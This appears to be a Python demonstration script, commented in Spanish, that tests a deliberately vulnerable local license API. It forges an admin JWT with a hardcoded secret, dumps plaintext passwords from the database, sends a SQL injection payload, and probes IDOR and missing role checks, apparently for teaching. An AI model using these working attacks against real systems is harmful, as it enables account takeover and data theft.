"""
Script de demostración de vulnerabilidades - MLB
Prueba todos los comandos del guion contra la API vulnerable (puerto 5000)
"""
import requests
import json
import jwt
import sqlite3

BASE = "http://127.0.0.1:5000"

print("=" * 60)
print("  PROBANDO VULNERABILIDADES - API VULNERABLE - MLB")
print("=" * 60)

# Login para obtener tokens
admin_token = requests.post(f"{BASE}/login", json={"username": "admin", "password": "admin123"}).json()["token"]
user1_token = requests.post(f"{BASE}/login", json={"username": "user1", "password": "password1"}).json()["token"]
user2_token = requests.post(f"{BASE}/login", json={"username": "user2", "password": "password2"}).json()["token"]
print("[OK] Logins correctos")

# VULN 1: CWE-798 - Token forjado con secreto conocido
print("\n" + "-" * 60)
print("VULN 1: CWE-798 - JWT Secret Hardcodeado")
print("-" * 60)
forged = jwt.encode(
    {"user_id": 1, "username": "admin", "role": "admin", "exp": 9999999999},
    "super_secret_123",
    algorithm="HS256",
)
print(f"Token forjado: {forged[:60]}...")
r = requests.get(f"{BASE}/licenses/1", headers={"Authorization": f"Bearer {forged}"})
print(f"Status: {r.status_code} (200 = VULNERABLE)")
print(f"Respuesta: {json.dumps(r.json(), indent=2, ensure_ascii=False)}")

# VULN 2: CWE-256 - Contraseñas en texto plano
print("\n" + "-" * 60)
print("VULN 2: CWE-256 - Contraseñas en texto plano")
print("-" * 60)
conn = sqlite3.connect("vulnerable_app/licenses.db")
cursor = conn.cursor()
cursor.execute("SELECT username, password FROM users")
for row in cursor.fetchall():
    print(f"  {row[0]} | {row[1]}")
conn.close()
print("(Todas las contraseñas visibles en texto plano)")

# VULN 3: CWE-89 - SQL Injection
print("\n" + "-" * 60)
print("VULN 3: CWE-89 - SQL Injection")
print("-" * 60)
sqli_payload = "' OR '1'='1"
r = requests.get(
    f"{BASE}/search",
    params={"q": sqli_payload},
    headers={"Authorization": f"Bearer {user1_token}"},
)
print(f"Payload: {sqli_payload}")
print(f"Status: {r.status_code}")
data = r.json()
print(f"Licencias obtenidas: {data['count']} (devuelve TODAS = VULNERABLE)")
for lic in data["results"]:
    print(f"  - {lic['license_number']} | {lic['client']} | owner_id={lic['owner_id']}")

# VULN 4: CWE-862 - IDOR
print("\n" + "-" * 60)
print("VULN 4: CWE-862 - IDOR (Broken Access Control)")
print("-" * 60)
r = requests.get(f"{BASE}/licenses/1", headers={"Authorization": f"Bearer {user2_token}"})
print(f"user2 intenta ver licencia 1 (de user1)")
print(f"Status: {r.status_code} (200 = VULNERABLE)")
if r.status_code == 200:
    lic = r.json()["license"]
    print(f"  Licencia: {lic['license_number']}")
    print(f"  Owner real: {lic['owner_id']} (user1=id 2)")
    print(f"  user2 (id 3) la ve sin restriccion")

# VULN extra: Sin separacion de roles
print("\n" + "-" * 60)
print("VULN extra: Sin separacion de roles")
print("-" * 60)
r = requests.post(
    f"{BASE}/licenses",
    json={"client": "Empresa Test MLB", "product": "ProductoTest", "date": "2026-06-06"},
    headers={"Authorization": f"Bearer {user1_token}"},
)
print(f"user1 (rol: user) intenta crear licencia")
print(f"Status: {r.status_code} (201 = VULNERABLE, user no deberia poder crear)")

print("\n" + "=" * 60)
print("  TODAS LAS VULNERABILIDADES CONFIRMADAS")
print("=" * 60)
